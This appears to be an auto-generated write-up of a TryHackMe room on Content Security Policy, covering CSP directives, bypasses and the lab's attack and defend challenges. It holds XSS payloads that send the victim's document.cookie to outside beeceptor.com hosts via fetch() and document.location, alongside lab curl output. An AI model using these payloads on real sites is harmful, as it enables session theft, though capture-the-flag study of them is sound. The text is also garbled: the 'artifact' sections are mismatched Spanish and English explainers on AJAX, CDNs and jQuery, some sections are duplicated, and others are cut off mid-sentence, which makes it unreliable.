# Content Security Policy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F2742452F5BDA8D7`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Content Security Policy.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Content%20Security%20Policy.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

To deploy the machine, go to the CSP Sandbox task. Attack challenges require you to bypass the CSP header sent by the webpage and exfiltrate the administrator's cookies. For methods on how you can achieve this, refer to the _Bypassing CSP_ task of this room. _For verification, all challenges are accessed by a bot locally (localhost)._ Answer the questions below Flag for attack-1 <REDACTED_FLAG>* Flag for attack-2 <REDACTED_FLAG>* Flag for attack-3 <REDACTED_FLAG>* Flag for attack-4 <REDACTED_FLAG>* Flag for attack-5 <REDACTED_FLAG>* Flag for attack-6 <REDACTED_FLAG>* Flag for attack-7 The 404 error looks kinda weird... <REDACTED_FLAG>*

## Concept

To deploy the machine, go to the CSP Sandbox task. Attack challenges require you to bypass the CSP header sent by the webpage and exfiltrate the administrator's cookies. For methods on how you can achieve this, refer to the _Bypassing CSP_ task of this room. _For verification, all challenges are accessed by a bot locally (localhost)._ Answer the questions below Flag for attack-1 <REDACTED_FLAG>* Flag for attack-2 <REDACTED_FLAG>* Flag for attack-3 <REDACTED_FLAG>* Flag for attack-4 <REDACTED_FLAG>* Flag for attack-5 <REDACTED_FLAG>* Flag for attack-6 <REDACTED_FLAG>* Flag for attack-7 The 404 error looks kinda weird... <REDACTED_FLAG>*

## Objective

Reproduce the documented solution for Content Security Policy and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Introduction
- Directives
- Sources
- Creating a Content Security Policy

## Tools

burpsuite, curl, python, file, cyberchef

## Phases

### analysis: Introduction

﻿Welcome to the CSP room! In this room, you'll learn what CSP is, what it's used for, and how to exploit flaws in a flawed CSP configuration. If you don't know what XSS (Cross-site scripting) is, I would recommend checking out the XSS room, as you'll need to have some experience with XSS. What is CSP? Content Security Policy, or CSP, is a policy usually sent via an HTTP response header from the webserver to your browser when requesting a page that describes which sources of content the browser s

Documented artifact:
Content Security Policy (CSP) es un mecanismo de seguridad que te permite especificar qué recursos (como scripts, imágenes, etc.) un navegador web debe cargar y ejecutar para un sitio web en particular. Esto ayuda a prevenir ataques de inyección de scripts maliciosos, como el robo de sesión o la suplantación de identidad, mediante la restricción de la carga de contenido de origen desconocido.

Un ejemplo de configuración de CSP es el siguiente:

`Content-Security-Policy: default-src 'self'; img-src 'self' img.example.com; script-src 'self' code.jquery.com`

En este ejemplo, el navegador sólo permitirá que se carguen imágenes desde el mismo origen ( 'self' ) o desde img.example.com , y sólo permitirá que se ejecuten scripts desde el mismo origen o desde code.jquery.com.

### analysis: Directives

The CSP specification contains quite a few directives. In this room, we'll focus on the most popular and important ones, but if you'd like to dive deeper into CSP directives, I'd recommend checking out the MDN page about them. Some of the more commonly used directives are: default-src - As the name states, this directive is used as the default, which means if a certain resource is trying to be loaded and there isn't a directive specified for its type, it falls back to default-src to verify if it

Documented artifact:
AJAX es el acrónimo de Asynchronous JavaScript and XML. Es una técnica que permite a los desarrolladores web hacer peticiones a un servidor web y actualizar sólo una parte de una página web sin tener que recargar la página completa. Esto permite crear aplicaciones web más interactivas y fluidas.

Un ejemplo de cómo se realiza una petición AJAX con el objeto XMLHttpRequest es el siguiente:

`var xhttp = new XMLHttpRequest(); xhttp.onreadystatechange = function() {     if (this.readyState == 4 && this.status == 200) {        // Aqui se maneja la respuesta del servidor        document.getElementById("demo").innerHTML = this.responseText;     } }; xhttp.open("GET", "ajax_info.txt", true); xhttp.send();`

En este ejemplo se crea un nuevo objeto XMLHttpRequest, se define una función para manejar la respuesta del servidor, se abre una conexión GET con el archivo "ajax_info.txt" y se envía la petición al servidor. Si el servidor responde con éxito, la respuesta se insert

### exploitation: Sources

Sources After a directive in the policy comes a list of sources that specify wherefrom the particular resources are allowed to be loaded. Here are some of the most commonly used sources: This source is a wildcard, which means content for that specific directive can be loaded from anywhere. It's recommended not to use this source for script-src as it will essentially allow loading scripts from any URL. 'none' - This is the opposite of the wildcard (*) source as it fully disallows loading resource

Documented artifact:
Un Content Delivery Network (CDN) es un sistema distribuido de servidores que ayudan a reducir la latencia y el ancho de banda al entregar contenido web a los usuarios. Estos servidores están ubicados en diferentes regiones geográficas y tienen como objetivo entregar contenido a los usuarios desde el servidor más cercano a su ubicación, lo que reduce la latencia y mejora la velocidad de carga de la página web.

Un ejemplo de cómo funciona un CDN es el siguiente:

1.  Un usuario solicita una página web.
2.  El navegador envía una solicitud al servidor CDN.
3.  El servidor CDN selecciona el servidor más cercano al usuario.
4.  El servidor CDN entrega la página web al usuario desde el servidor seleccionado.

Los CDN son especialmente útiles para sitios web con un gran tráfico y/o contenido estático pesado (como imágenes, videos, etc.) ya que reducen la carga en el servidor principal y mejoran la experiencia del usuario al entregar el contenido de manera más rápida.

### analysis: Creating a Content Security Policy

Now that we've mentioned some of the most commonly used sources, we can talk about how to build your security policy for your website. For a more interactive way of building your policy, I'd recommend report-uri.com's CSP generator as it's a great tool that you can use to experiment with various CSP settings without having to type them out manually. When creating a CSP policy, I would recommend setting the default-src directive to 'self'. This ensures all resources by default will only be allowe

Documented artifact:
jQuery is a JavaScript library that makes it easier to interact with HTML documents, handle events, create animations, and develop cross-browser JavaScript applications. jQuery simplifies a lot of the complicated tasks that are common in JavaScript, making it a popular choice for web developers.

A CDN (Content Delivery Network) is a network of servers distributed around the world that work together to deliver web content to users based on their geographic location. cdnjs is a free and open-source content delivery network for popular JavaScript libraries, including jQuery. By using a CDN, developers can reduce the load on their own servers and improve the performance and reliability of their websites by taking advantage of the globally distributed network of servers provided by cdnjs.

When you include jQuery from the cdnjs the browser will look for a copy of jQuery stored on the CDN's servers, rather than on your own server, which can potentially speed up the lo

### exploitation: Bypassing a Content Security Policy

Since we now know how to create content security policies, let's learn how to find bypasses for them. If you're looking for a quick way to check if your policy has any potential bypass vectors in it, I would recommend using Google's CSP Evaluator. It's able to detect various mistakes in any CSP configuration. JSONP endpoints ﻿Some sites may serve JSONP endpoints which call a JavaScript function in their response. If the callback function of these can be changed, they could be used to bypass the

Documented artifact:
XHR (XMLHttpRequest) is an API in the form of an object that allows web pages to send and receive data from a server asynchronously, without the need to refresh the entire page. This allows web pages to update their content dynamically, without the user having to navigate to a new page or refresh the current page.

XHR requests are commonly used in AJAX (Asynchronous JavaScript and XML) applications to dynamically update the content of a web page without requiring a full page refresh. When a web page makes an XHR request, it sends an HTTP request to a server-side endpoint, such as a PHP script or a JSON file, and waits for a response. The response can be in the form of XML, HTML, JSON or plain text. Once the response is received, JavaScript code on the web page can update the page's content using the data from the response.

The `XMLHttpRequest` API is supported by all major web browsers, including Internet Explorer, Google Chrome, Firefox, Safari and Edge.

You c

### exploitation: CSP Sandbox :: Attack challenges

To deploy the machine, go to the CSP Sandbox task. Attack challenges require you to bypass the CSP header sent by the webpage and exfiltrate the administrator's cookies. For methods on how you can achieve this, refer to the _Bypassing CSP_ task of this room. _For verification, all challenges are accessed by a bot locally (localhost)._ Answer the questions below Flag for attack-1 <REDACTED_FLAG>* Flag for attack-2 <REDACTED_FLAG>* Flag for attack-3 <REDACTED_FLAG>

**Expected:** https://book.hacktricks.xyz/pentesting-web/content-security-policy-csp-bypass

https://www.perimeterx.com/tech-blog/2020/csp-bypass-vuln-disclosure/
CVE-2020-6519

document.querySelector('DIV').innerHTML="";

payload to use for challenge

fetch(`https://urcsp.free.beeceptor.com/${document.cookie}`)

eval(document.location='https://urcsp.free.beeceptor.com/'.concat(document.cookie))

┌──(kali㉿kali)-[~/nappy]
└─$ curl http://{target_ip}:3001/ -I
HTTP/1.1 200 OK
X-Powered-By: Express
Content-Security-Policy: default-src * 'unsafe-inline';  (here)
Content-Type: text/html; charset=utf-8
Content-Length: 390
ETag: W/"186-PB8tVHaonwWPTr4sUZCK/MqA5KY"
Date: Thu, 12 Jan 2023 01:24:23 GMT
Connection: keep-alive

enter text:

fetch(`https://witty.free.beeceptor.com/${document.cookie}`)

or

eval(document.location='http
...
┌──(kali㉿kali)-[~/nappy]
└─$ curl http://{target_ip}:3002/ -I
HTTP/1.1 200 OK
X-Powered-By: Express
Content-Security-Policy: default-src *; style-src 'self'; script-src data:
Content-Type: text

### analysis: CSP Sandbox :: Defend challenges

To deploy the machine, go to the CSP Sandbox task. Defend challenges require you to defend the website from XSS attacks by creating a CSP header that blocks them, whilst allowing the legitimate scripts to execute. Answer the questions below What is the flag for defend-1? <REDACTED_FLAG>* What is the flag for defend-2? <REDACTED_FLAG>* What is the flag for defend-3? <REDACTED_FLAG>* [[Biblioteca]]

**Expected:** http://{target_ip}:3008/defend-1.js

const defend1Real = true;
console.log('__defend-1_REAL=' + defend1Real);

┌──(kali㉿kali)-[~/nappy]
└─$ curl http://{target_ip}:3008/ -I
HTTP/1.1 200 OK
X-Powered-By: Express
Content-Type: text/html; charset=utf-8
Content-Length: 559
ETag: W/"22f-UkwilPDk3jkDrMwbmYqT0VEU9E0"
Date: Thu, 12 Jan 2023 18:14:11 GMT
Connection: keep-alive

adding: Content-Security-Policy: script-src 'self'

so enter

script-src 'self'

The attackers have sent the following:
const defend1Real=0||console.log("__EVIL__")

You have successfully defended the server against attackers!  
Here's your reward: <REDACTED_FLAG>
...
┌──(kali㉿kali)-[~/nappy]
└─$ curl http://{target_ip}:3009/ -I
HTTP/1.1 200 OK
X-Powered-By: Express
Content-Type: text/html; charset=utf-8
Content-Length: 615
ETag: W/"267-BP86b/pS4qwW5ko90IpiLspvqsM"
Date: Thu, 12 Jan 2023 18:17:44 GMT
Connec

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Content Security Policy.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Content%20Security%20Policy.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
